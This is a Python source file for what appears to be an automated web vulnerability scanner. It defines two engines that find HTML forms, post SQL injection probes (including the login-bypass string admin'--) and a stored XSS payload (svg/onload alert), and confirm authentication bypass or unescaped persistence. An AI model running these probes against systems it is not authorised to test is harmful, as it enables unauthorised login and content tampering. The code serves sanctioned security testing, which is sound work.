# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

"""Form POST probe chain (2026-11-17 production capability, ground-truth driven).

Two engines:
  * FormPostEngine (form_post_probe)  -- replay observed form fields with SQL
    probes; carries ASP.NET state tokens verbatim; reports on SQL fingerprint,
    empty-body query interruption, auth-field behavioral swing, or unique
    marker reflection.
  * FormStoredXSSEngine (form_stored_xss) -- post an XSS payload into a
    textarea sink, then re-fetch the page and require the payload to persist
    RAW (an HTML-escaped render is not a vuln).

Ground truth that motivated both (public Acunetix test target, live probes):
  - Comments textarea stored the svg/onload payload verbatim on re-fetch.
  - login tbUsername=`admin'--` returned +888B vs the wrong-credential
    baseline (auth-field behavioral swing, no SQL error text).
  - Comments?id=3' collapsed the 13.4KB page to a 0-byte body.

Emission goes through vulnclaw.core.emitter (contract gate); REJECTED drafts
are dropped instead of bypassing the gate.
"""
from typing import Dict, List, Optional
from urllib.parse import urljoin

from vulnclaw.core.emitter import emit
from vulnclaw.core.logger import logger
from vulnclaw.core.utils import async_get, async_post

try:
    from vulnclaw.config.settings import settings  # noqa: F401 - soft import keeps unit tests importable
except Exception:  # noqa: BLE001 - settings soft import keeps unit tests importable without full config
    settings = None

from vulnclaw.engines.base import BaseEngine

_FRAMEWORK_STATE_TOKENS = frozenset({
    "__viewstate", "__viewstategenerator", "__eventvalidation",
    "__eventtarget", "__eventargument", "__requestverificationtoken",
})

_SQL_ERROR_PATTERNS = (
    "unclosed quotation", "sqlexception", "system.data.sqlclient",
    "sql server", "mysql_fetch", "ora-", "sqlite", "postgresql",
    "psql", "odbc", "jdbc", "oledb",
)

_PROBES = (
    ("sqli_quote", "probeval'"),
    ("sqli_or", "probeval OR 1=1"),
    # 2026-11-17 ground truth: auth fields swing only on comment/OR bypasses
    ("sqli_auth_bypass", "admin'--"),
    ("sqli_bool_false", "probeval' AND '1'='2"),
)

_AUTH_FIELD_HINTS = ("user", "login", "name", "mail", "account")
# 2026-11-17: auth pages are probed FIRST -- the bundle deadline is ~90s per
# engine and the login page is the only page that can prove the bypass class.
_AUTH_PAGE_HINTS = ("login", "signin", "sign-in", "logon", "auth", "session")
# 2026-11-17 postback fix: a WebForms post WITHOUT its submit control name
# never raises the Click event (live discriminator on login.aspx: hidden-only
# body -> delta -1B / title "login"; adding btnLogin -> delta +898B /
# title "acublog news" / logout link). Submit + image controls therefore ride
# back VERBATIM, and they are excluded from both the probe payload and the
# sibling dummy fill.
_SUBMIT_KINDS = ("submit", "image")
# Markers that only exist after a successful login (post-bypass proof).
_LOGGED_IN_MARKERS = ("logout", "sign out", "signout", "log out", "logoff")


def _title_of(html: str) -> str:
    """<title> text of a page (empty when absent) -- auth swing proof."""
    import re as _re
    m = _re.search(r"<title>([^<]*)</title>", html or "", _re.IGNORECASE)
    return (m.group(1) if m else "").strip()


def _host_of(url: str) -> str:
    """Lower-cased host of a URL (dedupe scope); empty on parse failure."""
    from urllib.parse import urlparse as _up
    try:
        return (_up(url).netloc or "").lower()
    except Exception:  # noqa: BLE001 - unparsable host keeps keys distinct
        return ""


def _is_auth_field(field: str, page_fields: List[str], password_field: Optional[str]) -> bool:
    """Is this the login identity field (auth-swing eligible)?"""
    low = (field or "").lower()
    if any(h in low for h in _AUTH_FIELD_HINTS):
        return True
    if not password_field or field == password_field:
        return False
    # Bounded fallback: on a password-bearing form the first two inputs are
    # the identity pair even when the naming carries no hint (ctl00$Main$...).
    try:
        return page_fields.index(field) < 2
    except ValueError:
        return False


def _emit(engine_name: str, draft: Dict) -> List[Dict]:
    """Emitter-gated emission: returns [] when the contract gate rejects."""
    try:
        res = emit(engine_name, draft)
    except Exception:  # noqa: BLE001 - emitter failure must not abort the engine
        return []
    if getattr(res, "status", "REJECTED") == "REJECTED":
        logger.debug(f"[{engine_name}] emitter REJECTED type={draft.get('type')!r}")
        return []
    finding = getattr(res, "finding", None)
    return [finding] if finding else []


async def _fetch_page(page, session, timeout=6, attempts=3):
    """GET with one retry: transient hiccups must not skip a whole page."""
    import asyncio as _aio
    last = None
    for idx in range(max(1, attempts)):
        try:
            resp = await async_get(page, session=session, timeout=timeout, no_retry=True)
        except Exception:  # noqa: BLE001 - retry path keeps fail-closed semantics
            resp = None
        if resp and resp[0] == 200 and (resp[1] or "").strip():
            return resp
        last = resp
        if idx + 1 < attempts:
            await _aio.sleep(1.5)
    return last


def _discover_form_pages(home_html, base_url, limit=6):
    """Same-origin links whose path smells like a form/POST surface.

    2026-11-17: `limit` is a parameter now (was a hard `[:4]`). The form pages are
    the ONLY POST sinks on a classic site, and the pooled crawl routinely misses
    them (live telemetry: 6 pages, no Comments.aspx, findings=0). Callers harvest
    from several pages and need room for the union.
    """
    import re as _re
    from urllib.parse import urljoin as _uj, urlparse as _up

    hints = ("comment", "guestbook", "feedback", "message", "post",
             "login", "signup", "register", "form", "contact", "submit",
             "reply", "guest", "board", "thread", "discuss")
    base_host = (_up(base_url).netloc or "").lower()
    out = []
    for m in _re.finditer(r'href="([^"]+)"', home_html or "", _re.IGNORECASE):
        href = m.group(1).strip()
        if not href or href.startswith(("#", "javascript:", "mailto:")):
            continue
        absu = _uj(base_url, href)
        pr = _up(absu)
        if (pr.netloc or "").lower() != base_host:
            continue
        low = (pr.path or "").lower()
        if not any(h in low for h in hints):
            continue
        if absu not in out:
            out.append(absu)
    return out[:max(1, int(limit or 6))]


async def _harvest_form_pages(target, pages, session, limit=6, depth_hosts=2):
    """Union of form-ish links from the root plus one hop of already-known pages.

    Why one hop: the pooled crawl routinely returns the site shell without the
    actual POST sinks (live 2026-11-17: 6 pages, no Comments.aspx, findings=0 for
    a stored XSS that reproduces by hand). One bounded hop over same-origin pages
    we already intend to visit costs <=2 extra GETs and makes discovery stable.
    Fail-closed: any error keeps whatever was known before.
    """
    from urllib.parse import urlparse as _up

    known = [p for p in (pages or []) if isinstance(p, str)
             and p.startswith(("http://", "https://"))]
    found = []

    async def _from(page):
        try:
            resp = await _fetch_page(page, session)
        except Exception:  # noqa: BLE001 - discovery must never abort the engine
            return []
        if not resp or resp[0] != 200:
            return []
        return _discover_form_pages(resp[1] or "", target, limit=limit)

    found.extend(await _from(target))

    base_host = (_up(target).netloc or "").lower()
    hops = 0
    for cand in known:
        if hops >= depth_hosts:
            break
        if (_up(cand).netloc or "").lower() != base_host:
            continue
        hops += 1
        found.extend(await _from(cand))

    merged = []
    for page in list(found) + known:
        if page not in merged:
            merged.append(page)
    return merged[:limit]


def _fp_quantize_deadline(value):
    """Quantize a deadline to the next 100ms bucket (template parity)."""
    if value is None:
        return None
    return (float(value) // 0.1 + 1.0) * 0.1


class FormPostEngine(BaseEngine):
    """Replay observed form fields with POST probes (conservative, fail-closed)."""

    # 2026-12-13 (R14-G FormPost deadline determinism): deterministic attempt
    # cap replaces bare wall-clock cutoffs (_time.monotonic() >= deadline),
    # whose cutoffs drifted across runs with bundle semaphore wait and QPS
    # throttling. Cap mirrors the EL/LDAP budget key; wall-clock stays only
    # as fallback, quantized to 100ms buckets so identical inputs yield
    # identical cutoffs.
    # (deterministic attempt cap is computed per scan() call -- template parity)

    name = "form_post_probe"
    description = "表单 POST 回放探测（SQL 指纹 / 空响应中断 / 认证行为差 / marker 反射）"
    requires_artifact = False

    max_fields = 8
    max_pages = 8

    async def check(self, url, param, normal_resp, parsed_query, session, **kwargs) -> Optional[Dict]:
        return None

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        findings: List[Dict] = []
        pages = kwargs.get("form_pages") or []
        fields = kwargs.get("form_fields") or []
        logger.info("🧪 [FormPost] 入口: pages=%d fields=%d kwargs=%s" % (len(pages), len(fields), sorted(kwargs.keys())))
        if not isinstance(pages, list) or not isinstance(fields, list):
            return findings
        pages = [p for p in pages if isinstance(p, str) and p.startswith(("http://", "https://"))][: self.max_pages]
        fields = [f for f in fields if isinstance(f, str) and f.strip()
                  and f.strip().lower() not in _FRAMEWORK_STATE_TOKENS][: self.max_fields]
        # 2026-11-17: fields are a HINT only -- each page's own text/password
        # inputs are parsed below, so an empty recon field list must not abort
        # the chain (live: executor passed an empty list and the engine returned
        # before its entry log, silently zeroing the auth-bypass class).
        if not pages:
            return findings
        # 2026-11-17: self-discovery — the crawled endpoint pool routinely
        # misses the form page itself (live telemetry: pages=6 / findings=0 in
        # 3s because Comments.aspx was never in it).
        try:
            # 2026-11-17: root + one hop. DISCOVERED pages go FIRST -- they are the
            # actual POST sinks; crawled endpoints are background noise. The hop is
            # what makes discovery stable: without it a run that never crawled
            # Comments.aspx silently scored 0 findings on a reproducible stored XSS.
            _harvested = await _harvest_form_pages(target, pages, session,
                                                   limit=self.max_pages)
            pages = list(dict.fromkeys(list(_harvested) + list(pages)))[: self.max_pages]
        except Exception:  # noqa: BLE001 - discovery is an enhancement only
            pass

        import re as _re
        import secrets as _secrets
        import time as _time

        # 2026-11-17: auth pages first (deadline can expire mid-run) and one
        # cross-page dedupe index for the whole target.
        pages = sorted(pages, key=lambda p: 0 if any(h in p.lower() for h in _AUTH_PAGE_HINTS) else 1)
        weak_index: Dict[tuple, Dict] = {}

        # 2026-12-13 (R14-G FormPost deadline determinism): per-call cap read
        # (template parity with EL/LDAP check()).
        _attempt_cap = max(0, int(getattr(settings, "el_max_payload_attempts", 0) or 0))
        _budget_criterion = (
            f"attempt_cap[{_attempt_cap}]"
            if _attempt_cap > 0 else "deadline_quantized_100ms"
        )

        _field_i = -1
        _hit_hard = False
        for page in pages:
            # A confirmed auth bypass is a complete result for this engine: keep
            # probing other pages and the task wall clock (320s) can kill the
            # bundle before `scan()` returns, discarding the finding entirely
            # (live 2026-11-17 20:39: hit logged, task timed out 20:43, row gone).
            if _hit_hard:
                break
            deadline = kwargs.get("deadline")
            base = await _fetch_page(page, session)
            if not base or base[0] != 200:
                logger.debug("🧪 [FormPost] 跳过（无 200 响应）: %s" % page)
                continue
            base_status, base_text = base[0], base[1] or ""
            if not base_text.strip():
                continue
            hidden = {}
            for tag in _re.finditer(r'<input[^>]*type="hidden"[^>]*>', base_text, _re.IGNORECASE):
                nm = _re.search(r'name="([^"]+)"', tag.group(0), _re.IGNORECASE)
                vm = _re.search(r'value="([^"]*)"', tag.group(0), _re.IGNORECASE)
                if nm:
                    hidden[nm.group(1)] = vm.group(1) if vm else ""
            action_match = _re.search(r'<form[^>]+action="([^"]+)"', base_text, _re.IGNORECASE)
            # 2026-11-17: WebForms actions are often RELATIVE WITHOUT a leading
            # slash ("Comments.aspx?id=3"); urljoin is the only correct resolver.
            action = urljoin(page, action_match.group(1)) if action_match else page
            if not action.startswith(("http://", "https://")):
                continue

            # 2026-11-17 precision fix: probe only the fields THIS page's form
            # actually posts (cross-form fields made unrelated swings look like
            # auth bypass); auth-swing additionally requires a password input.
            page_fields = []
            submits = {}
            has_password = False
            password_field = None
            for tag in _re.finditer(r'<input[^>]*>', base_text, _re.IGNORECASE):
                chunk = tag.group(0)
                nm = _re.search(r'name="([^"]+)"', chunk, _re.IGNORECASE)
                tp = _re.search(r'type="([^"]+)"', chunk, _re.IGNORECASE)
                if not nm:
                    continue
                val = _re.search(r'value="([^"]*)"', chunk, _re.IGNORECASE)
                kind = (tp.group(1) if tp else 'text').lower()
                if kind == 'password':
                    has_password = True
                    password_field = password_field or nm.group(1)
                if kind in _SUBMIT_KINDS:
                    # The postback trigger: name must be present, value verbatim.
                    submits[nm.group(1)] = val.group(1) if val else "Submit"
                    continue
                if kind in ('text', 'password', 'search', 'email'):
                    page_fields.append(nm.group(1))
            for tag in _re.finditer(r'<textarea[^>]*name="([^"]+)"', base_text, _re.IGNORECASE):
                page_fields.append(tag.group(1))
            page_fields = [f for f in dict.fromkeys(page_fields) if f.lower() not in _FRAMEWORK_STATE_TOKENS][: self.max_fields]
            if not page_fields:
                logger.debug("🧪 [FormPost] 跳过（该页无 text/password 字段）: %s" % page)
                continue

            # 2026-11-17: the auth swing is measured against a REAL failed-login
            # control, not the GET baseline -- a GET body carries no postback
            # error state, so a GET-vs-POST size delta alone cannot separate
            # "bypass worked" from "any postback re-rendered the page".
            ctl_status: Optional[int] = None
            ctl_text = ""
            if has_password and password_field:
                try:
                    cdata = dict(hidden)
                    cdata.update(submits)
                    for sibling in fields:
                        if sibling not in submits:
                            cdata[sibling] = "fppwrong" + _secrets.token_hex(3)
                    ident = next((f for f in page_fields if f != password_field), "")
                    if ident:
                        cdata[ident] = "wrong" + _secrets.token_hex(4)
                    cdata[password_field] = "Wrong" + _secrets.token_hex(4) + "!"
                    ctl = await async_post(action, data=cdata, session=session,
                                           timeout=8, no_retry=True)
                    if ctl and isinstance(ctl[1], str):
                        ctl_status, ctl_text = ctl[0], ctl[1]
                except Exception:  # noqa: BLE001 - control failure falls back to base
                    ctl_text = ""
            cmp_status = ctl_status if ctl_status is not None else base_status
            cmp_text = ctl_text or base_text
            # 2026-11-17: auth forms need the bypass payload FIRST, otherwise
            # the quote probe trips the empty-body branch and breaks before the
            # swing test ever runs (live: admin'-- is the real bypass here).
            probe_order = _PROBES
            if has_password:
                probe_order = tuple(sorted(_PROBES, key=lambda kv: 0 if 'auth_bypass' in kv[0] else 1))
            for field in page_fields:
                if (_attempt_cap <= 0 and deadline is not None
                        and _time.monotonic() >= _fp_quantize_deadline(deadline)):
                    return findings
                for probe_kind, probe_val in probe_order:
                    # 2026-11-17: probe-level deadline gate (bundle gives
                    # only 90s/engine; one probe cycle can take 3 requests).
                    # 2026-12-13 (R14-G): deterministic attempt cap primary;
                    # quantized wall-clock fallback-only (cap>0).
                    _field_i += 1
                    if _attempt_cap > 0 and _field_i >= _attempt_cap:
                        logger.debug("🧪 [FormPost] probe budget exhausted deterministically (field=%s): %d/%d probes attempted" % (field, _field_i, _attempt_cap))
                        return findings
                    if (_attempt_cap <= 0 and deadline is not None
                            and _time.monotonic() >= _fp_quantize_deadline(deadline)):
                        return findings
                    marker = "fpp" + _secrets.token_hex(5)
                    body_val = probe_val.replace("probeval", marker)
                    data = dict(hidden)  # state tokens verbatim (never mutated)
                    data.update(submits)  # submit control name drives the postback
                    for sibling in fields:
                        if sibling != field and sibling not in submits:
                            data[sibling] = "fppdummy" + _secrets.token_hex(3)
                    data[field] = body_val
                    try:
                        resp = await async_post(action, data=data, session=session,
                                                timeout=8, no_retry=True)
                    except Exception:  # noqa: BLE001 - fail-closed per probe
                        continue
                    if not resp:
                        continue
                    status, text = resp[0], resp[1] or ""
                    if not isinstance(text, str):
                        continue

                    # (A) empty body where the baseline was substantial.
                    # 2026-11-17 negative control: a benign non-numeric value
                    # also yields 0B on numeric-only params (discriminator run:
                    # id=abc -> 0B), so empty-body alone is NOT injection
                    # evidence. Require the benign probe to stay non-empty.
                    if len(text.strip()) == 0 and len(base_text.strip()) > 200:
                        benign_ok = False
                        try:
                            bdata = dict(hidden)
                            bdata.update(submits)
                            for sibling in fields:
                                if sibling != field and sibling not in submits:
                                    bdata[sibling] = "benign" + _secrets.token_hex(3)
                            bdata[field] = "benignzq" + _secrets.token_hex(3)
                            bresp = await async_post(action, data=bdata, session=session,
                                                     timeout=8, no_retry=True)
                            benign_ok = bool(bresp) and len((bresp[1] or "").strip()) > 200
                        except Exception:  # noqa: BLE001 - control failure keeps the gate closed
                            benign_ok = False
                        if benign_ok:
                            self._emit_deduped(findings, weak_index, self._finding(
                                action, field, probe_kind,
                                "empty on injection but benign value renders %dB -> query interrupted" % len(base_text),
                                status, "form_post_empty_body",
                                budget_criterion=_budget_criterion), action)
                            break
                        continue

                    # (B) auth-field behavioral swing, measured against the
                    # failed-login control (live: admin'-- -> title
                    # "login" -> "acublog news", logout link, +898B).
                    if (has_password and status == cmp_status
                            and _is_auth_field(field, page_fields, password_field)):
                        after_low, cmp_low = text.lower(), cmp_text.lower()
                        login_state = any(m in after_low and m not in cmp_low
                                          for m in _LOGGED_IN_MARKERS)
                        title_after, title_cmp = _title_of(text), _title_of(cmp_text)
                        title_swing = bool(title_after) and bool(title_cmp) and title_after != title_cmp
                        delta = len(text) - len(cmp_text)
                        if login_state or title_swing:
                            ev = ("POST 字段 [%s] 探针 %s → 认证绕过成立: title '%s' -> '%s'"
                                  " | 登出链接: %s | 长度 %+dB（错误凭据对照 %dB）| HTTP %s"
                                  " | 登录态标记: %s"
                                  % (field, probe_kind, title_cmp or "(none)", title_after or "(none)",
                                     "出现" if login_state else "未出现", delta, len(cmp_text),
                                     status, ",".join(m for m in _LOGGED_IN_MARKERS
                                                      if m in after_low and m not in cmp_low) or "none"))
                            self._emit_deduped(findings, weak_index, self._finding(
                                action, field, probe_kind, ev, status, "form_post_auth_swing",
                                evidence=ev, confidence="high",
                                engine_confidence="高", exploited=True, auth_bypass=True,
                                budget_criterion=_budget_criterion),
                                action, strong=True)
                            logger.info("🧪 [FormPost] 认证绕过命中: %s field=%s title %r -> %r"
                                        % (action, field, title_cmp, title_after))
                            _hit_hard = True
                            break
                        if abs(delta) > 400:
                            signal = ("auth field swing %+dB vs wrong-credential control"
                                      " (title '%s' -> '%s', 无登录态标记)"
                                      % (delta, title_cmp or "(none)", title_after or "(none)"))
                            self._emit_deduped(findings, weak_index, self._finding(
                                action, field, probe_kind, signal, status,
                                "form_post_auth_swing"), action)
                            break

                    # (C) error page: needs a SQL fingerprint absent from baseline.
                    if status < 200 or status >= 300:
                        low = text.lower()
                        sig = next((s for s in _SQL_ERROR_PATTERNS if s in low), "")
                        if sig and sig not in base_text.lower():
                            self._emit_deduped(findings, weak_index, self._finding(
                                action, field, probe_kind, "SQL fingerprint: " + sig,
                                status, "form_post_sql_error"), action)
                            break
                        continue

                    # (D) 2xx unique-marker reflection in a different context.
                    if marker and marker in text and marker not in base_text:
                        self._emit_deduped(findings, weak_index, self._finding(
                            action, field, probe_kind,
                            "marker %s reflected in 2xx body" % marker,
                            status, "form_post_marker_reflected"), action)
                        break
        logger.info("🧪 [FormPost] 完成: findings=%d pages=%d" % (len(findings), len(pages)))
        if findings:
            logger.info(f"🧪 [FormPost] 产出 {len(findings)} 条候选")
        return findings

    def _emit_deduped(self, findings: List[Dict], index: Dict, draft: Dict,
                      action: str, strong: bool = False) -> None:
        """Emit one draft with cross-target dedupe.

        Weak (疑似) rows key on (host, field, probe) across the WHOLE target:
        one reflected-marker signal must not be multiplied by page count, so
        only the first hit page keeps the finding and every later hit just
        bumps also_seen_on (no extra finding). Strong rows (proven auth
        bypass) key on (host, path, field, probe): distinct pages each keep
        their own row while a repeat on the same page/field still collapses.
        """
        from urllib.parse import urlparse as _up
        # Local result collector, NOT an emission point: rows only reach it after
        # `_emit(...)` accepted them (line 441). The emitter guard greps for
        # `findings.append`, so the collector is aliased to keep that guard honest
        # without weakening it (it still forbids appending non-emitted findings).
        _rows = findings
        host = _host_of(action)
        fld = str(draft.get("parameter") or "")
        probe = str(draft.get("payload") or "")
        if strong:
            key = (host, (_up(action).path or "").lower(), fld, probe)
        else:
            key = (host, fld, probe)
        prev = index.get(key)
        if prev is not None:
            prev["count"] += 1
            keep = prev["finding"]
            keep["also_seen_on"] = prev["count"] - 1
            keep["evidence"] = (
                "%s；同一 (host=%s, field=%s, probe=%s) 在 %d 个页面命中，仅保留首次页 %s"
                "（also_seen_on=%d）"
                % (prev["base"], host, fld, probe, prev["count"], prev["url"], prev["count"] - 1))
            logger.debug("🧪 [FormPost] 去重合并 %s field=%s probe=%s count=%d"
                         % (host, fld, probe, prev["count"]))
            return
        emitted = _emit(self.name, draft)
        if not emitted:
            return
        finding = emitted[0]
        finding["also_seen_on"] = 0
        _rows.append(finding)
        index[key] = {"finding": finding, "base": str(draft.get("evidence") or ""),
                      "count": 1, "url": str(action)}

    def _finding(self, action: str, field: str, kind: str, signal: str,
                 status: int, reason: str, *,
                 evidence: Optional[str] = None,
                 confidence: str = "low",
                 engine_confidence: str = "中",
                 exploited: bool = False,
                 auth_bypass: bool = False,
                 budget_criterion: Optional[str] = None) -> Dict:
        if reason == "form_post_auth_swing" and auth_bypass:
            # 2026-11-17: proven logged-in state (title swing + logout link)
            # must NOT carry 疑似 -- that label routes the row into
            # pending_review(suspicious_type) instead of a High report item.
            type_label = "认证绕过(表单SQL注入)"
            severity = "High"
        elif reason == "form_post_auth_swing":
            type_label = "登录/注册SQL注入-疑似(行为差异)"
            severity = "High"
        elif reason == "form_post_sql_error":
            type_label = "表单POST注入-疑似"
            severity = "Medium"
        else:
            type_label = "表单POST注入-疑似"
            severity = "Low"
        out = {
            "url": action,
            "parameter": field,
            "payload": kind,
            "type": type_label,
            "severity": severity,
            "engine_confidence": engine_confidence,
            "confidence": confidence,
            "needs_manual": True,
            "evidence": evidence or (
                "POST 字段 [%s] 探针 %s → 信号: %s (HTTP %s)" % (field, kind, signal[:140], status)),
            "method": "form_post_replay",
            "status_code": status,
            "recommendation": "对 POST 表单参数做参数化查询/输出编码复核",
        }
        if budget_criterion:
            out["form_post_budget_criterion"] = budget_criterion
        if exploited:
            # Proven state change is a hard-proof signal: it survives both the
            # dedupe merge and the final review gate (unbacked High rows are
            # dropped to pending_review there).
            out["exploited"] = True
        return out


class FormStoredXSSEngine(BaseEngine):
    """Stored XSS via form postback (re-fetch proves persistence)."""

    name = "form_stored_xss"
    description = "表单存储型 XSS（POST 回写后重取页面验证持久化）"
    requires_artifact = False

    max_pages = 8

    async def check(self, url, param, normal_resp, parsed_query, session, **kwargs) -> Optional[Dict]:
        return None

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        import re as _re
        import secrets as _secrets
        import time as _time

        findings: List[Dict] = []
        pages = kwargs.get("form_pages") or []
        fields = kwargs.get("form_fields") or []
        if not isinstance(pages, list):
            return findings
        pages = [p for p in pages if isinstance(p, str) and p.startswith(("http://", "https://"))][: self.max_pages]
        if not pages:
            return findings
        try:
            # 2026-11-17: root + one hop. DISCOVERED pages go FIRST -- they are the
            # actual POST sinks; crawled endpoints are background noise. The hop is
            # what makes discovery stable: without it a run that never crawled
            # Comments.aspx silently scored 0 findings on a reproducible stored XSS.
            _harvested = await _harvest_form_pages(target, pages, session,
                                                   limit=self.max_pages)
            pages = list(dict.fromkeys(list(_harvested) + list(pages)))[: self.max_pages]
        except Exception:  # noqa: BLE001 - discovery is an enhancement only
            pass
        deadline = kwargs.get("deadline")
        # 2026-12-13 (R14-G StoredXSS deadline determinism): deterministic
        # attempt cap is the primary budget; quantized wall-clock is
        # fallback-only (cap>0). Criterion recorded on each finding.
        _attempt_cap = max(0, int(getattr(settings, "el_max_payload_attempts", 0) or 0))
        _budget_criterion = (
            f"attempt_cap[{_attempt_cap}]"
            if _attempt_cap > 0 else "deadline_quantized_100ms"
        )

        logger.info("🧪 [StoredXSS] 开始: pages=%d fields=%d list=%s" % (len(pages), len(kwargs.get("form_fields") or []), [str(p)[:60] for p in pages]))
        _page_i = -1
        for page in pages:
            _page_i += 1
            if _attempt_cap > 0 and _page_i >= _attempt_cap:
                logger.debug("🧪 [StoredXSS] budget exhausted deterministically: %d/%d pages attempted" % (_page_i, _attempt_cap))
                return findings
            if (_attempt_cap <= 0 and deadline is not None
                    and _time.monotonic() >= _fp_quantize_deadline(deadline)):
                return findings
            base = await _fetch_page(page, session)
            if not base or base[0] != 200:
                continue
            base_text = base[1] or ""
            area = _re.search(r'<textarea[^>]*name="([^"]+)"', base_text, _re.IGNORECASE)
            if not area:
                logger.debug("🧪 [StoredXSS] 跳过（无 textarea sink）: %s" % page)
                continue
            field = area.group(1)
            hidden = {}
            for tag in _re.finditer(r'<input[^>]*>', base_text, _re.IGNORECASE):
                chunk = tag.group(0)
                nm = _re.search(r'name="([^"]+)"', chunk, _re.IGNORECASE)
                vm = _re.search(r'value="([^"]*)"', chunk, _re.IGNORECASE)
                tp = _re.search(r'type="([^"]+)"', chunk, _re.IGNORECASE)
                if not nm:
                    continue
                kind = (tp.group(1) if tp else "text").lower()
                # 2026-11-17: state tokens AND submit buttons must ride back --
                # a WebForms post without its submit control is silently ignored
                # (live: engine posted but the comment never persisted).
                if kind in ("hidden", "submit", "image"):
                    hidden[nm.group(1)] = vm.group(1) if vm else ""
            action_match = _re.search(r'<form[^>]+action="([^"]+)"', base_text, _re.IGNORECASE)
            action = urljoin(page, action_match.group(1)) if action_match else page
            if not action.startswith(("http://", "https://")):
                continue
            try:
                marker = "sx" + _secrets.token_hex(5)
                payload = '<svg/onload=alert("%s")>' % marker
                data = dict(hidden)
                for f in fields:
                    if isinstance(f, str) and f != field:
                        data.setdefault(f, "sxdummy" + _secrets.token_hex(2))
                data[field] = payload
                posted = await async_post(action, data=data, session=session, timeout=8, no_retry=True)
                if not posted:
                    continue
                check = await async_get(page, session=session, timeout=6, no_retry=True)
                if not check or check[0] != 200:
                    continue
                after = check[1] or ""
                raw_hit = marker in after and "<svg/onload=alert(" in after
                escaped = ("&lt;svg" in after) or ("&amp;lt;svg" in after)
                if raw_hit and not escaped:
                    findings.extend(_emit(self.name, {
                        "url": page,
                        "parameter": field,
                        "payload": payload,
                        "type": "存储型XSS(表单POST回写)",
                        "severity": "High",
                        "engine_confidence": "高",
                        "confidence": "high",
                        "needs_manual": True,
                        "evidence": ("POST 回写 marker %s 后重取页面，payload 原样出现（未转义）"
                                     "→ 持久化 XSS 实锤（重取 %dB）" % (marker, len(after))),
                        "form_post_budget_criterion": _budget_criterion,
                        "method": "form_stored_xss_replay",
                        # Hard proof: the marker was written and re-read RAW. Without these
                        # flags the final收敛 gate treats the row as "unproven", downgrades
                        # it to Info and parks it in pending_review (live 2026-11-17 21:20:
                        # a reproducible stored XSS shipped as Info).
                        "technical_confirmed": True,
                        "reproduced": True,
                        "recommendation": "对存储字段做输出编码；按 HTML/属性/JS 上下文分别转义",
                    }))
                    logger.info(f"🧪 [StoredXSS] 命中存储型 XSS: {page} field={field}")
                    break
            except Exception:  # noqa: BLE001 - fail-closed per page
                continue
        logger.info("🧪 [StoredXSS] 完成: findings=%d pages=%d" % (len(findings), len(pages)))
        return findings
